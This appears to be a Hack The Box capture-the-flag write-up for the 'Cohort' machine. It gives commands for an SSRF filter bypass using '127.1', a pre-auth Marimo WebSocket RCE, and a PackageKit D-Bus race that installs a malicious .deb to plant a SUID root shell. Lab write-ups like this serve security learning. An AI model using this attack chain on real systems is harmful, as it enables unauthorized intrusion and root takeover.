---
title: "HTB Cohort — Write-up (Web / Easy)"
description: "Step-by-step resolution of the Cohort machine on Hack The Box: SSRF filter bypass, pre-auth RCE in Marimo (CVE-2026-39987), and privilege escalation via PackageKit (CVE-2026-41651)."
date: 2026-12-26
section: writeups
tags: [htb, linux, web, ssrf, rce, privesc, cve]
draft: false
---


## 1. Preparation & Reconnaissance

First, add the domain to `/etc/hosts` and lower the VPN interface MTU to prevent packet loss issues on HTB:

```bash
echo "TARGET_IP cohort.htb" | sudo tee -a /etc/hosts
sudo ip link set dev tun0 mtu 1300
```

An Nmap scan reveals ports **22 (SSH)** and **80/443 (Nginx)**. The TLS certificate is a wildcard `*.cohort.htb`, hinting at internal subdomains.

---

## 2. Phase 1: SSRF and Internal Vhost Discovery

On `https://cohort.htb/portal.html`, there is a form that validates a user-supplied URL. Intercepting the request shows it hits:

```http
POST /api/validate
Content-Type: application/json

{"url":"http://example.com","format":"JSON"}
```

The server blocks literal internal addresses (`127.0.0.1`), but the filter can be bypassed using the shorthand loopback representation **`127.1`**:

```bash
curl -sk https://cohort.htb/api/validate -X POST \
  -H 'Content-Type: application/json' \
  -d '{"url":"http://127.1/status","format":"JSON"}'
```

### Information Leak via `/status`
The `/status` endpoint leaks internal Nginx upstream configuration:

```json
{
  "name": "notebooks",
  "host": "nb-1be3782a8afd3ad5.cohort.htb",
  "target": "127.0.0.1:8888",
  "note": "internal analyst workspace, not for external use"
}
```

This reveals a random internal vhost and a local service on port `8888`. Add it to `/etc/hosts`:

```bash
echo "TARGET_IP nb-1be3782a8afd3ad5.cohort.htb" | sudo tee -a /etc/hosts
```

---

## 3. Phase 2: Identifying Marimo & Pre-Auth RCE (CVE-2026-39987)

Through SSRF, we query the internal service at `http://127.1:8888/`. The HTML returns `<title>marimo</title>`, and hitting `/api/version` reveals version **0.20.4**.

Marimo 0.20.4 is vulnerable to **CVE-2026-39987**, a **pre-authentication RCE** in the `/terminal/ws` WebSocket endpoint (it skips the `validate_auth()` check present on other endpoints).

### Exploitation
Use a Python WebSocket client targeting the internal vhost so Nginx routes the request to `127.0.0.1:8888`:

```bash
sudo apt install -y python3-websocket
python3 marimo_shell.py TARGET_IP
```

The script connects to `wss://TARGET_IP/terminal/ws` with the header `Host: nb-1be3782a8afd3ad5.cohort.htb` and spawns a PTY shell as `marimo`.

Read the user flag:
```bash
cat /home/marimo/user.txt
```

---

## 4. Phase 3: Privilege Escalation via PackageKit (CVE-2026-41651)

Enumeration shows **PackageKit 1.2.8**, vulnerable to **CVE-2026-41651** (Pack2TheRoot). This is a **TOCTOU race condition** over D-Bus:

1. Send an `InstallFiles` transaction with `SIMULATE=4` (passes the polkit authorization check without prompting for credentials).
2. In the same batch, send another `InstallFiles` call with `NONE=0` (actual installation of a malicious `.deb`).
3. PackageKit fails to re-validate permissions and executes the package's `postinst` script as **root**.

### Exploitation
Transfer the full exploit (`exploit.py` from `0xv01d`, which builds the `.deb` files via `dpkg-deb`) to `/tmp` on the target and run it:

```bash
python3 /tmp/exploit.py
```

The script creates a malicious `.deb` whose `postinst` copies `/bin/bash` to `/tmp/.suid_bash` with SUID permissions. After the D-Bus race succeeds:

```bash
/tmp/.suid_bash -p
cat /root/root.txt
```

**Machine completed.**

---

## 5. Attack Chain Summary

| Phase | Vector | Result |
| :--- | :--- | :--- |
| 1. SSRF | Filter bypass via `127.1` → `/status` | Discovered vhost `nb-...cohort.htb` and port `8888` |
| 2. Web RCE | Unauthenticated `/terminal/ws` in Marimo 0.20.4 (CVE-2026-39987) | Shell as `marimo` + `user.txt` |
| 3. Privesc | D-Bus TOCTOU race in PackageKit (CVE-2026-41651) | SUID bash → root + `root.txt` |

---

## 6. Key Takeaways

1. **Alternative loopback representations:** Basic filters looking for `127.0.0.1` can be bypassed with `127.1`, `0`, `0.0.0.0`, or decimal notation.
2. **Host-header routing:** Services bound to `127.0.0.1` can still be reached externally if the reverse proxy (Nginx) routes by vhost.
3. **Identifying internal services:** During SSRF testing, requesting `/` and health/version endpoints (`/api/version`, `/health`) identifies software and helps find relevant CVEs.
4. **D-Bus TOCTOU:** Privileged services accepting multiple messages in a single transaction must re-validate flags at each step to prevent authorization bypasses.
